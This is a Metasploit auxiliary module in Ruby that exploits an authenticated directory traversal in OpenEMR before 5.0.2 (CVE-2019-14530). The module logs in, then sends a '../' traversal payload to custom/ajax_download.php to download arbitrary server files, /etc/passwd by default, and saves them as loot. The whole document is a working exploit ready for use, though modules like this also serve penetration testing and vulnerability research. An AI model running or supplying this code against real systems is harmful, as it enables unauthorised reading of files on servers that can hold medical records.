class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 5.0.2 Authenticated Path Traversal Arbitrary File Download',
        'Description' => %q{
          This module exploits an authenticated directory traversal vulnerability
          in custom/ajax_download.php in OpenEMR prior to 5.0.2 (CVE-2019-14530).
          An authenticated attacker can supply a traversal sequence in the fileName
          parameter to download any file readable by the web server user (e.g. www-data)
          from server storage.
        },
        'Author' => [
          'Ron Jost (Hacker5preme)', # Original PoC author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2019-14530'],
          ['EDB', '50037']
        ],
        'DisclosureDate' => 'Jun 16, 2021',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default']),
        OptString.new('TARGETFILE', [true, 'File path to read from server', '/etc/passwd'])
      ]
    )
  end

  def run
    print_status('Attempting authentication to OpenEMR...')

    auth_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')
    auth_params = "auth=login&site=#{datastore['SITE']}"

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => auth_uri,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response received from target during authentication')
      return
    end

    if res.body.include?('error=1&site=') || res.body.include?('login_screen.php') || res.body.include?('Authentication failed')
      print_error('Authentication failed')
      return
    end

    print_good('Authentication successful')

    session_cookie = res.get_cookies
    if session_cookie.empty?
      print_error('Failed to obtain session cookie')
      return
    end

    print_status("Attempting to read file: #{datastore['TARGETFILE']}")

    traversal_payload = "../../../../../../../../..#{datastore['TARGETFILE']}"
    exploit_uri = normalize_uri(target_uri.path, 'custom', 'ajax_download.php')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => exploit_uri,
      'cookie' => session_cookie,
      'vars_get' => {
        'fileName' => traversal_payload
      }
    )

    unless res
      print_error('No response received from target during file read')
      return
    end

    if res.code != 200 || res.body.empty?
      print_error('Failed to retrieve file content')
      return
    end

    file_content = res.body

    if file_content.include?('error') && file_content.length < 100
      print_error('File read failed or file does not exist')
      return
    end

    print_good('File content:')
    print_line(file_content)

    loot_path = store_loot(
      'openemr.traversal',
      'text/plain',
      datastore['RHOST'],
      file_content,
      datastore['TARGETFILE'],
      'OpenEMR Path Traversal File Read'
    )
    print_good("File saved to: #{loot_path}")
  end
end